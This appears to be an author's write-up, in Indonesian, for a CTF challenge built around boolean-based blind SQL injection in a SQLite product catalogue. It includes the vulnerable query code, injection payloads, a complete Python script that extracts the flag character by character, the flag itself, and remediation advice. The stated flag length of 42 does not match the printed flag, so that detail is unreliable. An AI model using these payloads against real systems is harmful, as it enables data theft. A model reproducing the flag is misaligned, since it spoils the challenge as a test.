# AUTHOR_WRITEUP — Blind Alley (Challenge 14)

## 1. Challenge Overview

Katalog produk (`GET /products?category=`). Query diinterpolasi langsung ke SQL SQLite.
Error ditelan → halaman kosong generik. Flag ada di tabel `secrets(k,v)`, baris `k='flag'`.

## 2. Intended Vulnerability

Blind SQL injection, boolean-based. Oracle: ada baris produk vs `No products found`.

## 3. Vulnerable Code

`src/app.py:products`:

```python
q = f"SELECT name, price FROM products WHERE category = '{cat}'"
rows = db.execute(q).fetchall()
...
except Exception:
    rows = []  # errors swallowed → blind
```

## 4. Why it is Vulnerable

Input `category` mengalir mentah ke query. Tidak ada error yang bocor, tapi perbedaan
konten (produk vs kosong) memberi 1 bit informasi per request — cukup untuk ekstraksi.

## 5. Recon

1. `GET /products?category=strings` → 2 produk.
2. `GET /products?category=nosuchcat` → `No products found`.
3. `GET /products?category=strings' AND '1'='1` → produk (true).
4. `GET /products?category=strings' AND '1'='2` → kosong (false) → injectable, blind boolean.

## 6. Intended Exploitation

```bash
BASE="http://localhost:8014/products?category="
true_cond()  { curl -s "$BASE$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))" "$1")" | grep -q "Owl Guitar"; }

# 1. confirm secrets table
true_cond "strings' AND (SELECT count(*) FROM secrets)=1 -- "
# 2. flag length
true_cond "strings' AND length((SELECT v FROM secrets WHERE k='flag'))=42 -- "
# 3. extract char by char
true_cond "strings' AND substr((SELECT v FROM secrets WHERE k='flag'),1,1)='O' -- "
```

Script ekstraksi penuh (stdlib only):

```python
import urllib.parse, urllib.request
BASE = "http://localhost:8014/products?category="
ALPHABET = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789_{}"
def ask(cond):
    q = f"strings' AND ({cond}) -- "
    body = urllib.request.urlopen(BASE + urllib.parse.quote(q), timeout=5).read().decode()
    return "Owl Guitar" in body
flag = ""
for pos in range(1, 60):
    for ch in ALPHABET:
        if ask(f"substr((SELECT v FROM secrets WHERE k='flag'),{pos},1)='{ch}'"):
            flag += ch
            print(flag, flush=True)
            break
    else:
        break
    if flag.endswith("}"):
        break
print("FLAG:", flag)
# → OWL{bl1nd_4ll3y_b00l34n_0r4cl3_pwn3d_14d5f9}
```

## 7. Flag Location

`/app/flag.txt` di-seed ke SQLite (`secrets` table) saat init. Disajikan HANYA via blind extraction.
Flag: `OWL{bl1nd_4ll3y_b00l34n_0r4cl3_pwn3d_14d5f9}`. Tidak ada di HTML/JS/Dockerfile.

## 8. Expected Result

Peserta menemukan oracle boolean → memetakan tabel `secrets` → mengekstrak flag ~42 request × alfabet
(atau biner lebih cepat). Boolean-based dipilih agar stabil (tanpa timing).

## 9. Difficulty Reasoning

Medium+: bukan error-based / union langsung (itu level Medium). Butuh (1) menyadari tidak ada error
tapi ada perbedaan perilaku, (2) membangun oracle, (3) menulis loop ekstraksi. Database kecil
(1 baris secret) agar ekstraksi cepat.

## 10. Remediation

- Parameterized query: `db.execute("... WHERE category = ?", (cat,))`.
- Validasi allowlist kategori (`strings|percussion|keys`).
- Error handling seragam + WAF bukan pengganti fix; least-privilege DB user tanpa akses tabel secrets.
